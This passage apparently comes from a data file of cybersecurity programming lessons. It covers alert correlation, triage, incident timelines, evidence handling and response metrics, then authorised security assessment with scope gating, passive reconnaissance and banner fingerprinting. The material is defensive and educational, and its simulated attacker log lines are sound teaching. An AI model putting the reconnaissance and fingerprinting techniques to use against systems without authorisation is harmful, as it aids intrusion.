                           "ip": event["ip"], "user": event["user"],
                           "failures": len(recent), "at": event["t"]})
    return alerts

for alert in brute_force_then_success(events):
    print(alert)
print()
print("omar's single failure long before his success does not fire the rule")`,
    output: `{'rule': 'brute force then success', 'severity': 'high', 'ip': '203.0.113.7', 'user': 'sara', 'failures': 3, 'at': 61}

omar's single failure long before his success does not fire the rule`,
    algorithmExplanation: "Single events are rarely interesting; patterns are. A correlation rule looks for a combination within a time window — here at least three failed logins followed by a success from the same address. The window matters: too wide and normal behaviour (a forgotten password on Monday, a successful login on Friday) triggers false alarms; too narrow and slow attacks slip through. Rules should state the entity they group by (address, user, host), the threshold and the window explicitly, and every alert should carry the evidence that produced it.",
    steps: [
        { line: 10, text: "The rule's parameters: three failures within five minutes." },
        { line: 15, text: "The rule is anchored on a successful login." },
        { line: 17, text: "Collect failures from the same address inside the window before that success." },
        { line: 20, text: "Only fire when the threshold is met." },
        { line: 21, text: "The alert carries the rule, the entity and the evidence count." },
        { line: 29, text: "One failure, and long before the success: correctly not an alert." },
    ],
    challenge: {
        title: "Add a Second Condition",
        difficulty: "Advanced",
        description: "Extend the rule so it only fires if the successful login also came from an address that has never been seen for that user before. Give omar a history and show the rule staying quiet for him.",
        hint: "Keep a set of known addresses per user and check membership before raising the alert."
    }
},
{
    id: 2259,
    order: 915.003,
    title: "Alert Scoring and Deduplication",
    category: "cyber-security",
    tag: "Detection & Response • Triage",
    description: "Score alerts by rule severity and asset value, suppress repeats of the same alert within a window, and produce a short queue an analyst can actually work through.",
    concepts: ["alert fatigue", "deduplication", "scoring", "suppression"],
    codeExample: `RULE_SEVERITY = {"brute force then success": 8, "port scan": 3, "malware signature": 9}
ASSET_VALUE = {"10.4.0.3": 10, "10.2.0.5": 6, "10.1.4.20": 3}

raw_alerts = [
    {"t": 10, "rule": "port scan", "asset": "10.2.0.5"},
    {"t": 40, "rule": "port scan", "asset": "10.2.0.5"},
    {"t": 75, "rule": "port scan", "asset": "10.2.0.5"},
    {"t": 90, "rule": "brute force then success", "asset": "10.4.0.3"},
    {"t": 200, "rule": "malware signature", "asset": "10.1.4.20"},
    {"t": 700, "rule": "port scan", "asset": "10.2.0.5"},
]
SUPPRESS_WINDOW = 300

queue, last_seen = [], {}
for alert in raw_alerts:
    key = (alert["rule"], alert["asset"])
    if key in last_seen and alert["t"] - last_seen[key]["t"] <= SUPPRESS_WINDOW:
        last_seen[key]["repeats"] += 1
        continue
    entry = {**alert, "repeats": 1,
             "score": RULE_SEVERITY[alert["rule"]] * ASSET_VALUE[alert["asset"]]}
    last_seen[key] = entry
    queue.append(entry)

print(f"{len(raw_alerts)} raw alerts -> {len(queue)} to review\\n")
for entry in sorted(queue, key=lambda a: -a["score"]):
    repeats = f" (+{entry['repeats'] - 1} repeats)" if entry["repeats"] > 1 else ""
    print(f"score {entry['score']:>3}  t={entry['t']:<4} {entry['rule']:<26} "
          f"{entry['asset']}{repeats}")`,
    output: `6 raw alerts -> 4 to review

score  80  t=90   brute force then success   10.4.0.3
score  27  t=200  malware signature          10.1.4.20
score  18  t=10   port scan                  10.2.0.5 (+2 repeats)
score  18  t=700  port scan                  10.2.0.5`,
    algorithmExplanation: "A detection system that produces hundreds of alerts a day trains analysts to ignore it — alert fatigue is a security failure in itself. Two mechanisms keep the queue workable. Deduplication collapses repeats of the same rule on the same asset within a window, keeping a count instead of a new alert. Scoring multiplies the rule's severity by the value of the affected asset, so a modest rule on a database outranks a noisy one on a workstation. The result is a short, ranked queue rather than a stream.",
    steps: [
        { line: 1, text: "How serious each rule is by itself." },
        { line: 2, text: "How much the affected system matters." },
        { line: 16, text: "Deduplicate by rule and asset together." },
        { line: 18, text: "Repeats inside the window increment a counter instead of adding noise." },
        { line: 21, text: "Score = rule severity × asset value." },
        { line: 25, text: "Six raw alerts become four to review: the three scans within the window collapse into one entry, and the later scan at t=700 is a new alert." },
    ],
    challenge: {
        title: "Escalate Persistent Noise",
        difficulty: "Intermediate",
        description: "A rule that keeps repeating may be real. After 5 suppressed repeats of the same key, raise a new alert with 'persistent' in its name and double the score.",
        hint: "Check the repeats counter when suppressing and emit a new queue entry when it crosses the limit."
    }
},
{
    id: 2260,
    order: 915.004,
    title: "Indicators of Compromise",
    category: "cyber-security",
    tag: "Detection & Response • Detection",
    description: "Match observations against a threat-intelligence feed of addresses, domains and file hashes, respect each indicator's expiry, and report matches with their confidence.",
    concepts: ["indicators of compromise", "threat intelligence", "matching", "indicator expiry"],
    codeExample: `feed = [
    {"type": "ip", "value": "203.0.113.77", "confidence": "high", "expires": 30},
    {"type": "domain", "value": "updates-cdn.test", "confidence": "medium", "expires": 5},
    {"type": "sha256", "value": "9f2c" + "0" * 60, "confidence": "high", "expires": 365},
    {"type": "ip", "value": "198.51.100.66", "confidence": "low", "expires": 0},
]
observations = [
    {"kind": "ip", "value": "203.0.113.77", "where": "firewall log"},
    {"kind": "domain", "value": "updates-cdn.test", "where": "DNS query from 10.1.4.20"},
    {"kind": "sha256", "value": "9f2c" + "0" * 60, "where": "file on 10.1.4.20"},
    {"kind": "ip", "value": "198.51.100.66", "where": "firewall log"},
    {"kind": "ip", "value": "93.184.216.34", "where": "firewall log"},
]

active = {(i["type"], i["value"]): i for i in feed if i["expires"] > 0}
matches = []
for obs in observations:
    indicator = active.get((obs["kind"], obs["value"]))
    if indicator:
        matches.append((indicator["confidence"], obs))

print(f"{len(matches)} matches against {len(active)} active indicators "
      f"({len(feed) - len(active)} expired)\\n")
order = {"high": 0, "medium": 1, "low": 2}
for confidence, obs in sorted(matches, key=lambda m: order[m[0]]):
    print(f"[{confidence:<6}] {obs['kind']:<7} {obs['value'][:20]:<22} seen in {obs['where']}")`,
    output: `3 matches against 3 active indicators (1 expired)

[high  ] ip      203.0.113.77           seen in firewall log
[high  ] sha256  9f2c0000000000000000   seen in file on 10.1.4.20
[medium] domain  updates-cdn.test       seen in DNS query from 10.1.4.20`,
    algorithmExplanation: "Threat intelligence feeds supply indicators of compromise: addresses, domains, URLs and file hashes associated with known malicious activity. Matching them against your own logs is cheap and finds known-bad activity quickly. Two cautions: indicators go stale — an address reassigned to an innocent service produces false positives, so expiry matters — and confidence varies, so a low-confidence match is a lead, not a verdict. Indicators catch what is already known; behavioural rules like the correlation lesson's are what catch the rest.",
    steps: [
        { line: 1, text: "Indicators with a type, a confidence level and a remaining lifetime." },
        { line: 7, text: "What was actually seen in this environment." },
        { line: 15, text: "Expired indicators are dropped before matching." },
        { line: 18, text: "Match on type and value together." },
        { line: 22, text: "Three matches; the expired low-confidence address is ignored." },
        { line: 25, text: "Highest confidence first — that is where to look." },
    ],
    challenge: {
        title: "Indicator Hit Rate",
        difficulty: "Intermediate",
        description: "Track how many alerts each feed produced and how many turned out to be true positives (you decide the outcomes), then print a hit rate per feed to decide which feed is worth keeping.",
        hint: "Group matches by a 'feed' field and divide confirmed true positives by total matches."
    }
},
{
    id: 2261,
    order: 915.005,
    title: "Building an Incident Timeline",
    category: "cyber-security",
    tag: "Detection & Response • Investigation",
    description: "Merge events from several systems into one ordered timeline, label the attack phase of each step, and see the shape of an incident from first access to exfiltration.",
    concepts: ["timeline", "attack phases", "evidence ordering", "investigation"],
    codeExample: `sources = {
    "sshd": [(940, "failed password for sara from 203.0.113.7"),
             (947, "accepted password for sara from 203.0.113.7")],
    "audit": [(952, "sara ran: sudo -l"), (960, "sara added key to /root/.ssh/authorized_keys"),
              (1310, "user svc_backup created")],
    "firewall": [(1005, "10.1.4.20 -> 203.0.113.7:443 1.8 GB"),
                 (1200, "10.1.4.20 -> 10.4.0.3:5432 allowed")],
}
PHASES = [
    ("failed password", "reconnaissance / brute force"),
    ("accepted password", "initial access"),
    ("sudo -l", "discovery"),
    ("authorized_keys", "persistence"),
    ("created", "persistence"),
    ("5432", "lateral movement"),
    ("GB", "exfiltration"),
]

timeline = sorted((t, source, text) for source, rows in sources.items() for t, text in rows)
for t, source, text in timeline:
    phase = next((p for key, p in PHASES if key in text), "")
    print(f"t={t:<5} {source:<9} {text:<52} {phase}")

print()
first, last = timeline[0][0], timeline[-1][0]
print(f"incident spans {last - first} minutes across {len(sources)} systems")`,
    output: `t=940   sshd      failed password for sara from 203.0.113.7            reconnaissance / brute force
t=947   sshd      accepted password for sara from 203.0.113.7          initial access
t=952   audit     sara ran: sudo -l                                    discovery
t=960   audit     sara added key to /root/.ssh/authorized_keys         persistence
t=1005  firewall  10.1.4.20 -> 203.0.113.7:443 1.8 GB                  exfiltration
t=1200  firewall  10.1.4.20 -> 10.4.0.3:5432 allowed                   lateral movement
t=1310  audit     user svc_backup created                              persistence

incident spans 370 minutes across 3 systems`,
    algorithmExplanation: "An investigation reconstructs what happened, in order, from evidence that lives in different systems. Merging events into a single timeline turns scattered lines into a story: a brute-force attempt, a successful login, privilege discovery, a persistence mechanism, movement to the database and a large outbound transfer. Labelling each step with an attack phase (many teams use the MITRE ATT&CK tactics) shows how far the attacker progressed and which detections were missing. Note the ordering here: the exfiltration was visible before the lateral movement, which is why timelines, not intuition, drive conclusions.",
    steps: [
        { line: 1, text: "Events from three systems, each with its own times." },
        { line: 9, text: "Keyword-to-phase mapping, a simple way to label steps." },
        { line: 19, text: "Flatten all sources into one list and sort by time." },
        { line: 21, text: "Label each event with the first phase whose keyword matches." },
        { line: 22, text: "The story runs from brute force to persistence to exfiltration." },
        { line: 26, text: "The span tells you how long the attacker had, and how late detection was." },
    ],
    challenge: {
        title: "Find the Gaps",
        difficulty: "Intermediate",
        description: "Print the interval between consecutive events and highlight any gap longer than 100 minutes — quiet periods often mean missing logs rather than an idle attacker.",
        hint: "Zip the timeline with itself offset by one and compare timestamps."
    }
},
{
    id: 2262,
    order: 915.006,
    title: "Triage: Severity and Priority",
    category: "cyber-security",
    tag: "Detection & Response • Triage",
    description: "Turn incident attributes — impact, affected assets and spread — into a priority level with a documented matrix, and order the day's incidents.",
    concepts: ["triage", "priority matrix", "impact", "consistency"],
    codeExample: `MATRIX = {
    ("high", "critical"): "P1", ("high", "standard"): "P2",
    ("medium", "critical"): "P2", ("medium", "standard"): "P3",
    ("low", "critical"): "P3", ("low", "standard"): "P4",
}
RESPONSE = {"P1": "immediate, page on-call", "P2": "within 1 hour",
            "P3": "within 1 business day", "P4": "scheduled work"}

incidents = [
    {"id": "INC-1", "what": "ransomware note on a file server", "impact": "high",
     "asset": "critical"},
    {"id": "INC-2", "what": "phishing email reported, no click", "impact": "low",
     "asset": "standard"},
    {"id": "INC-3", "what": "credential stuffing, one account taken", "impact": "medium",
     "asset": "critical"},
    {"id": "INC-4", "what": "laptop malware, cleaned by endpoint agent", "impact": "medium",
     "asset": "standard"},
]

for incident in incidents:
    incident["priority"] = MATRIX[(incident["impact"], incident["asset"])]

for incident in sorted(incidents, key=lambda i: i["priority"]):
    print(f"{incident['priority']}  {incident['id']}  {incident['what']:<44} "
          f"{RESPONSE[incident['priority']]}")`,
    output: `P1  INC-1  ransomware note on a file server             immediate, page on-call
P2  INC-3  credential stuffing, one account taken       within 1 hour
P3  INC-4  laptop malware, cleaned by endpoint agent    within 1 business day
P4  INC-2  phishing email reported, no click            scheduled work`,
    algorithmExplanation: "Triage decides what gets attention first, and it must be consistent between analysts and defensible afterwards. A published matrix maps impact and asset criticality to a priority, and each priority carries an agreed response time. Writing the matrix down removes argument in the middle of an incident and makes the reasoning reviewable: if a decision looks wrong later, you can see whether the matrix or the inputs were at fault. Priorities should be revisited as facts change — an incident that looked contained can be upgraded.",
    steps: [
        { line: 1, text: "Impact and asset criticality together determine the priority." },
        { line: 6, text: "Each priority has an agreed response expectation." },
        { line: 9, text: "Four incidents from one day." },
        { line: 21, text: "Apply the matrix rather than judging case by case." },
        { line: 23, text: "Work the queue in priority order." },
        { line: 24, text: "Ransomware on a critical asset is P1; a reported phish with no click is P4." },
    ],
    challenge: {
        title: "Add a Spread Factor",
        difficulty: "Intermediate",
        description: "Add a 'hosts_affected' count and promote any incident with more than 10 affected hosts by one priority level (P3 becomes P2, and so on). Re-run the queue.",
        hint: "Map priorities to numbers, subtract one with a floor of 1, and map back."
    }
},
{
    id: 2263,
    order: 915.007,
    title: "The Incident Response Lifecycle",
    category: "cyber-security",
    tag: "Detection & Response • Process",
    description: "Model an incident as a state machine through preparation, detection, containment, eradication, recovery and lessons learned, rejecting transitions that skip a step.",
    concepts: ["incident lifecycle", "state machine", "containment", "lessons learned"],
    codeExample: `ORDER = ["detected", "contained", "eradicated", "recovered", "closed"]

class Incident:
    def __init__(self, ident):
        self.ident = ident
        self.state = "detected"
        self.log = [(0, "detected")]

    def advance(self, state, at):
        expected = ORDER[ORDER.index(self.state) + 1]
        if state != expected:
            return f"refused: {self.state} -> {state} (next must be {expected})"
        self.state = state
        self.log.append((at, state))
        return f"{self.ident} is now {state}"

incident = Incident("INC-3")
print(incident.advance("recovered", 30))      # skipping containment
print(incident.advance("contained", 30))
print(incident.advance("eradicated", 95))
print(incident.advance("recovered", 150))
print(incident.advance("closed", 400))

print()
for (t1, s1), (t2, s2) in zip(incident.log, incident.log[1:]):
    print(f"{s1:<11} -> {s2:<11} {t2 - t1:>4} minutes")
print(f"total time to close: {incident.log[-1][0] - incident.log[0][0]} minutes")`,
    output: `refused: detected -> recovered (next must be contained)
INC-3 is now contained
INC-3 is now eradicated
INC-3 is now recovered
INC-3 is now closed

detected    -> contained     30 minutes
contained   -> eradicated    65 minutes
eradicated  -> recovered     55 minutes
recovered   -> closed       250 minutes
total time to close: 400 minutes`,
    algorithmExplanation: "Incident response follows a lifecycle: prepare before anything happens, detect and analyse, contain to stop the damage spreading, eradicate the attacker's access, recover services, and hold a lessons-learned review. Order matters — recovering before eradication puts a compromised system back into service, and containment before analysis can destroy evidence. Modelling the lifecycle as a state machine makes the process explicit and records how long each stage took, which is the raw material for the metrics lesson and for improving the response next time.",
    steps: [
        { line: 1, text: "The stages an incident moves through, in order." },
        { line: 9, text: "Only the next stage is accepted; skipping is refused with an explanation." },
        { line: 18, text: "Trying to recover before containing is rejected." },
        { line: 14, text: "Each accepted transition is timestamped." },
        { line: 25, text: "The log becomes a per-stage duration report." },
        { line: 27, text: "Total elapsed time, from detection to closure." },
    ],
    challenge: {
        title: "Allow a Reopen",
        difficulty: "Intermediate",
        description: "Real incidents sometimes go backwards: after recovery, new activity appears. Allow a transition from 'recovered' back to 'contained' with a reason, and record it distinctly in the log.",
        hint: "Add an explicit exception to the transition check and store the reason with the entry."
    }
},
{
    id: 2264,
    order: 915.008,
    title: "Containment Decisions",
    category: "cyber-security",
    tag: "Detection & Response • Response",
    description: "Choose containment actions by weighing how much they stop the attacker against how much they disrupt the business, and produce a plan with its trade-offs stated.",
    concepts: ["containment", "business impact", "evidence preservation", "action plans"],
    codeExample: `actions = [
    {"action": "isolate host from the network", "stops": 9, "disruption": 4,
     "evidence": "preserved"},
    {"action": "power off the host", "stops": 10, "disruption": 6, "evidence": "memory lost"},
    {"action": "disable the compromised account", "stops": 7, "disruption": 3,
     "evidence": "preserved"},
    {"action": "block the attacker's IP at the firewall", "stops": 4, "disruption": 1,
     "evidence": "preserved"},
    {"action": "shut down the whole application", "stops": 10, "disruption": 10,
     "evidence": "preserved"},
]

for a in actions:
    a["value"] = a["stops"] - a["disruption"] - (3 if a["evidence"] != "preserved" else 0)

print("plan (best value first):")
for a in sorted(actions, key=lambda a: -a["value"]):
    print(f"  value {a['value']:>3}  {a['action']:<42} disruption {a['disruption']}, "
          f"evidence {a['evidence']}")

chosen = [a for a in sorted(actions, key=lambda a: -a["value"])[:3]]
print("\\nrecommended now:", "; ".join(a["action"] for a in chosen))
print("held in reserve:", "; ".join(a["action"] for a in actions if a not in chosen))`,
    output: `plan (best value first):
  value   5  isolate host from the network              disruption 4, evidence preserved
  value   4  disable the compromised account            disruption 3, evidence preserved
  value   3  block the attacker's IP at the firewall    disruption 1, evidence preserved
  value   1  power off the host                         disruption 6, evidence memory lost
  value   0  shut down the whole application            disruption 10, evidence preserved

recommended now: isolate host from the network; disable the compromised account; block the attacker's IP at the firewall
held in reserve: power off the host; shut down the whole application`,
    algorithmExplanation: "Containment is a trade-off decision made under pressure. Every action stops some attacker activity and costs something: isolating a host preserves memory for forensics, powering it off destroys that evidence, and shutting down the whole application stops everything including the business. Scoring the options makes the reasoning explicit and reviewable afterwards, and keeping stronger measures in reserve leaves room to escalate. Whatever is chosen, preserve evidence first where you can, and tell the people whose work the action will interrupt.",
    steps: [
        { line: 1, text: "Each option scored for how much it stops and how much it disrupts." },
        { line: 14, text: "A simple value: effect minus disruption, with a penalty for destroying evidence." },
        { line: 17, text: "Rank the options." },
        { line: 21, text: "Take the three best-value actions now." },
        { line: 23, text: "Powering off and shutting down the application stay available if the situation worsens." },
    ],
    challenge: {
        title: "Reversibility",
        difficulty: "Advanced",
        description: "Add a 'reversible' flag and prefer reversible actions when two options score within 2 points of each other. Which choices change?",
        hint: "Sort by (value, reversible) and compare the top of the list with the previous run."
    }
},
{
    id: 2265,
    order: 915.009,
    title: "Evidence Integrity and Chain of Custody",
    category: "cyber-security",
    tag: "Detection & Response • Forensics",
    description: "Hash collected evidence, record who handled it and when, and verify later that nothing changed between collection and analysis.",
    concepts: ["evidence integrity", "hashing", "chain of custody", "verification"],
    codeExample: `import hashlib

def digest(content):
    return hashlib.sha256(content.encode()).hexdigest()

evidence = {}
custody = []

def collect(item, content, who, at):
    evidence[item] = {"content": content, "hash": digest(content)}
    custody.append((at, item, who, "collected"))

def transfer(item, who, at):
    custody.append((at, item, who, "received"))

def verify(item, content, who, at):
    ok = digest(content) == evidence[item]["hash"]
    custody.append((at, item, who, f"verified: {'match' if ok else 'MISMATCH'}"))
    return ok

collect("auth.log", "Sep 01 09:14 Failed password for sara...", "analyst A", "09:30")
collect("memory.raw", "<binary memory image>", "analyst A", "09:35")
transfer("auth.log", "analyst B", "10:00")

print("verify unchanged copy:", verify("auth.log", "Sep 01 09:14 Failed password for sara...",
                                       "analyst B", "10:05"))
print("verify edited copy:   ", verify("auth.log", "Sep 01 09:14 Failed password for SARA...",
                                       "analyst B", "10:06"))
print("\\nchain of custody:")
for at, item, who, what in custody:
    print(f"  {at}  {item:<11} {who:<10} {what}")`,
    output: `verify unchanged copy: True
verify edited copy:    False

chain of custody:
  09:30  auth.log    analyst A  collected
  09:35  memory.raw  analyst A  collected
  10:00  auth.log    analyst B  received
  10:05  auth.log    analyst B  verified: match
  10:06  auth.log    analyst B  verified: MISMATCH`,
    algorithmExplanation: "Evidence is only useful if you can show it did not change. Hashing each item at collection creates a fingerprint that can be re-checked at any later point; if the hash still matches, the copy is identical to what was collected. The chain of custody records who held each item and when, so every handover is accounted for. Together they let an investigation — or a court, or an insurer — trust the material. Collect in order of volatility (memory before disk), and work on copies, never on the original.",
    steps: [
        { line: 9, text: "Collection records the content's hash at the moment it was taken." },
        { line: 13, text: "Every handover adds a custody entry." },
        { line: 16, text: "Verification re-hashes the copy in hand and compares." },
        { line: 22, text: "Memory is collected first: it disappears when the machine is powered off." },
        { line: 27, text: "One changed character makes the hash differ and the verification fail." },
        { line: 30, text: "The complete custody record, ready to attach to the report." },
    ],
    challenge: {
        title: "Seal the Log Itself",
        difficulty: "Intermediate",
        description: "Chain the custody entries: each entry stores the hash of the previous one, so removing or editing an entry breaks the chain. Verify the whole chain and then tamper with one entry to show the break.",
        hint: "Store previous_hash with each entry and recompute the chain when verifying."
    }
},
{
    id: 2266,
    order: 915.01,
    title: "Post-Incident Metrics",
    category: "cyber-security",
    tag: "Detection & Response • Improvement",
    description: "Compute mean time to detect and to respond across incidents, compare them with targets, and turn the outcome into specific improvements.",
    concepts: ["MTTD", "MTTR", "targets", "continuous improvement"],
    codeExample: `from statistics import mean

incidents = [
    {"id": "INC-1", "breach": 0, "detected": 45, "contained": 60, "closed": 300},
    {"id": "INC-2", "breach": 0, "detected": 900, "contained": 960, "closed": 1500},
    {"id": "INC-3", "breach": 0, "detected": 20, "contained": 35, "closed": 180},
    {"id": "INC-4", "breach": 0, "detected": 610, "contained": 700, "closed": 2000},
]
TARGET_DETECT, TARGET_CONTAIN = 60, 120       # minutes

for i in incidents:
    i["ttd"] = i["detected"] - i["breach"]
    i["ttc"] = i["contained"] - i["detected"]

print(f"{'id':<7}{'detect':>8}{'contain':>9}  vs targets")
for i in incidents:
    flags = []
    if i["ttd"] > TARGET_DETECT:
        flags.append("slow detection")
    if i["ttc"] > TARGET_CONTAIN:
        flags.append("slow containment")
    print(f"{i['id']:<7}{i['ttd']:>8}{i['ttc']:>9}  {', '.join(flags) or 'within target'}")

print(f"\\nMTTD {mean(i['ttd'] for i in incidents):.0f} min (target {TARGET_DETECT})")
print(f"MTTC {mean(i['ttc'] for i in incidents):.0f} min (target {TARGET_CONTAIN})")
slow = [i["id"] for i in incidents if i["ttd"] > TARGET_DETECT]
print(f"improve detection coverage for: {', '.join(slow)}")`,
    output: `id       detect  contain  vs targets
INC-1        45       15  within target
INC-2       900       60  slow detection
INC-3        20       15  within target
INC-4       610       90  slow detection

MTTD 394 min (target 60)
MTTC 45 min (target 120)
improve detection coverage for: INC-2, INC-4`,
    algorithmExplanation: "After an incident closes, the numbers say where to invest. Mean time to detect measures how long an attacker operated unnoticed; mean time to contain measures how quickly the team acted once they knew. Compare both with agreed targets rather than admiring the average — one very slow detection can hide behind three fast ones, so list the incidents that missed the target individually. Each miss should lead to a specific change: a missing log source, an alert nobody owned, a runbook step that took too long.",
    steps: [
        { line: 9, text: "Agreed targets, in minutes." },
        { line: 12, text: "Time to detect: from the breach to the moment anyone noticed." },
        { line: 13, text: "Time to contain: from detection to the attacker being stopped." },
        { line: 18, text: "Flag each incident that missed a target." },
        { line: 24, text: "The averages are dragged up by the two slow detections." },
        { line: 26, text: "Name the incidents to review, which is where improvement starts." },
    ],
    challenge: {
        title: "Trend over Quarters",
        difficulty: "Intermediate",
        description: "Add a 'quarter' field, compute MTTD and MTTC per quarter, and print whether each metric improved or worsened compared with the previous quarter.",
        hint: "Group incidents by quarter, compute means per group and compare consecutive values."
    }
},
/* ── end of cy_06_detection ── */

/* ── expansion: cy_07_assessment ────────────────────────────────────────────
   Security Assessment in the Lab: scope, discovery, CVSS, validation and reporting.
   Placed after lesson #915 by `order`; ids 2267–2276. Output recorded from a real run. */
{
    id: 2267,
    order: 915.011,
    title: "Scope and Authorisation",
    category: "cyber-security",
    tag: "Security Assessment • Rules",
    description: "Encode an engagement's written scope as data and build a gate that refuses any target outside it — the first control in any legitimate security assessment.",
    concepts: ["rules of engagement", "authorisation", "scope", "out-of-scope targets"],
    codeExample: `import ipaddress
from datetime import date

ENGAGEMENT = {
    "client": "Example Shop Ltd",
    "authorised_by": "CTO, signed 2026-08-20",
    "networks": ["10.50.0.0/24"],
    "hosts": ["shop.lab.example.test"],
    "excluded": ["10.50.0.9"],          # payment terminal, explicitly excluded
    "window": (date(2026, 9, 1), date(2026, 9, 5)),
    "no_denial_of_service": True,
}

def in_scope(target, today):
    start, end = ENGAGEMENT["window"]
    if not start <= today <= end:
        return False, f"outside the test window {start} to {end}"
    if target in ENGAGEMENT["excluded"]:
        return False, "explicitly excluded"
    if target in ENGAGEMENT["hosts"]:
        return True, "named host"
    try:
        ip = ipaddress.ip_address(target)
    except ValueError:
        return False, "not a named host in scope"
    for net in ENGAGEMENT["networks"]:
        if ip in ipaddress.ip_network(net):
            return True, f"inside {net}"
    return False, "outside every authorised network"

today = date(2026, 9, 2)
for target in ["10.50.0.20", "shop.lab.example.test", "10.50.0.9", "10.60.0.4", "example.com"]:
    ok, why = in_scope(target, today)
    print(f"{'TEST  ' if ok else 'REFUSE'} {target:<24} {why}")
print()
print(f"authorised by: {ENGAGEMENT['authorised_by']}")
allowed = "not permitted" if ENGAGEMENT["no_denial_of_service"] else "permitted"
print("denial-of-service testing:", allowed)`,
    output: `TEST   10.50.0.20               inside 10.50.0.0/24
TEST   shop.lab.example.test    named host
REFUSE 10.50.0.9                explicitly excluded
REFUSE 10.60.0.4                outside every authorised network
REFUSE example.com              not a named host in scope

authorised by: CTO, signed 2026-08-20
denial-of-service testing: not permitted`,
    algorithmExplanation: "Security testing without written authorisation is not testing; it is an offence in most jurisdictions. Every engagement starts with rules of engagement: who authorised it, exactly which systems are in scope, what is excluded, when testing may happen, and which techniques are forbidden. Encoding that document as data and checking every target against it before acting makes the boundary mechanical rather than a matter of memory. Everything in this module runs against a laboratory environment that the exercise itself defines.",
    steps: [
        { line: 4, text: "The written scope as data: networks, named hosts, exclusions, window and limits." },
        { line: 16, text: "Testing outside the agreed window is not authorised." },
        { line: 18, text: "The payment terminal is excluded even though it sits inside the network range." },
        { line: 26, text: "Addresses are checked against the authorised ranges." },
        { line: 32, text: "Five targets: two allowed, three refused for different reasons." },
        { line: 38, text: "Forbidden techniques are recorded alongside the scope." },
    ],
    challenge: {
        title: "Log Every Check",
        difficulty: "Intermediate",
        description: "Record each scope decision with the target, the outcome and the reason, so the engagement report can prove that nothing outside scope was touched.",
        hint: "Append to a list inside in_scope() and print it as an appendix at the end."
    }
},
{
    id: 2268,
    order: 915.012,
    title: "Passive Reconnaissance from Records",
    category: "cyber-security",
    tag: "Security Assessment • Discovery",
    description: "Build an asset list for the engagement from records the client already has — DNS entries and issued certificates — without sending a single packet to their systems.",
    concepts: ["passive reconnaissance", "asset discovery", "shadow IT", "attack surface"],
    codeExample: `dns_records = {
    "shop.lab.example.test": "10.50.0.20",
    "api.lab.example.test": "10.50.0.21",
    "old-staging.lab.example.test": "10.50.0.35",
    "vpn.lab.example.test": "10.50.0.2",
}
certificates_issued = ["shop.lab.example.test", "api.lab.example.test",
                       "admin.lab.example.test", "shop.lab.example.test"]
known_inventory = {"shop.lab.example.test", "api.lab.example.test", "vpn.lab.example.test"}

discovered = set(dns_records) | set(certificates_issued)
print(f"{len(discovered)} names found in DNS and certificate records")
for name in sorted(discovered):
    address = dns_records.get(name, "no DNS record")
    tag = "in inventory" if name in known_inventory else "NOT IN INVENTORY"
    print(f"  {name:<32} {address:<16} {tag}")

print()
unknown = sorted(discovered - known_inventory)
print("candidates to confirm with the client before testing:", unknown)`,
    output: `5 names found in DNS and certificate records
  admin.lab.example.test           no DNS record    NOT IN INVENTORY
  api.lab.example.test             10.50.0.21       in inventory
  old-staging.lab.example.test     10.50.0.35       NOT IN INVENTORY
  shop.lab.example.test            10.50.0.20       in inventory
  vpn.lab.example.test             10.50.0.2        in inventory

candidates to confirm with the client before testing: ['admin.lab.example.test', 'old-staging.lab.example.test']`,
    algorithmExplanation: "Passive reconnaissance gathers information without touching the target: DNS records, certificate transparency logs, public documents, job adverts. It often finds assets the client's own inventory has forgotten — an old staging site, an admin host that once had a certificate — and those are exactly where weak configurations survive. Everything discovered must be confirmed against the authorised scope before any active testing: a name that resolves into the client's range may still belong to a third party, and testing it would be unauthorised.",
    steps: [
        { line: 1, text: "Names and addresses from the client's zone." },
        { line: 7, text: "Names that appear in issued certificates, including one with no DNS record." },
        { line: 11, text: "The union is the candidate asset list." },
        { line: 15, text: "Compare with what the client believes they run." },
        { line: 19, text: "Two forgotten assets: an old staging site and an admin host." },
        { line: 20, text: "Discovery output feeds the scope conversation, not immediate testing." },
    ],
    challenge: {
        title: "Spot the Naming Pattern",
        difficulty: "Intermediate",
        description: "Names often follow patterns (api, admin, staging, dev). From the discovered list, generate five more candidate names to ask the client about, without querying anything.",
        hint: "Take the domain suffix and combine it with a list of common prefixes."
    }
},
{
    id: 2269,
    order: 915.013,
    title: "Service Fingerprinting",
    category: "cyber-security",
    tag: "Security Assessment • Discovery",
    description: "Turn service banners collected in the lab into structured product and version records, and flag services whose version cannot be determined.",
    concepts: ["fingerprinting", "banners", "version extraction", "inventory"],
    codeExample: `import re

banners = {
    ("10.50.0.20", 22): "SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5",
    ("10.50.0.20", 443): "Server: nginx/1.18.0",
    ("10.50.0.21", 8080): "Server: Apache-Coyote/1.1",
    ("10.50.0.35", 80): "Server: nginx",
    ("10.50.0.35", 3306): "5.7.31-0ubuntu0.18.04.1",
}
PATTERNS = [
    (re.compile(r"SSH-2\\.0-OpenSSH_(\\S+?)(?:\\s|$)"), "openssh"),
    (re.compile(r"Server: nginx/(\\S+)"), "nginx"),
    (re.compile(r"Server: Apache-Coyote/\\S+"), "tomcat"),      # connector, not Tomcat's version
    (re.compile(r"^(\\d+\\.\\d+\\.\\d+)"), "mysql"),
]

inventory = []
for (host, port), banner in banners.items():
    product, version = "unknown", None
    for pattern, name in PATTERNS:
        match = pattern.search(banner)
        if match:
            product = name
            version = match.group(1) if match.groups() else None
            break
    inventory.append({"host": host, "port": port, "product": product, "version": version})
    shown = version or "version not disclosed"
    print(f"{host}:{port:<6} {product:<8} {shown}")

print()
unknown = [i for i in inventory if i["version"] is None]
print(f"{len(unknown)} service(s) need active version checks or client confirmation")`,
    output: `10.50.0.20:22     openssh  8.2p1
10.50.0.20:443    nginx    1.18.0
10.50.0.21:8080   tomcat   version not disclosed
10.50.0.35:80     unknown  version not disclosed
10.50.0.35:3306   mysql    5.7.31

2 service(s) need active version checks or client confirmation`,
    algorithmExplanation: "Fingerprinting turns raw banners into structured records — product and version — which is what vulnerability matching needs. Banners are convenient but unreliable: administrators can hide or change them, and some services disclose nothing, as the bare 'nginx' banner here shows. Backported security fixes are another trap: a Linux distribution may patch a vulnerability without changing the version string, so a version match is a lead to verify rather than a confirmed finding.",
    steps: [
        { line: 3, text: "Banners collected from lab hosts, keyed by host and port." },
        { line: 10, text: "One regular expression per product, capturing the version." },
        { line: 20, text: "Try each pattern until one matches." },
        { line: 26, text: "Store structured records, not free text." },
        { line: 24, text: "Two services disclose no usable version: the bare nginx banner, and Tomcat showing only its connector version." },
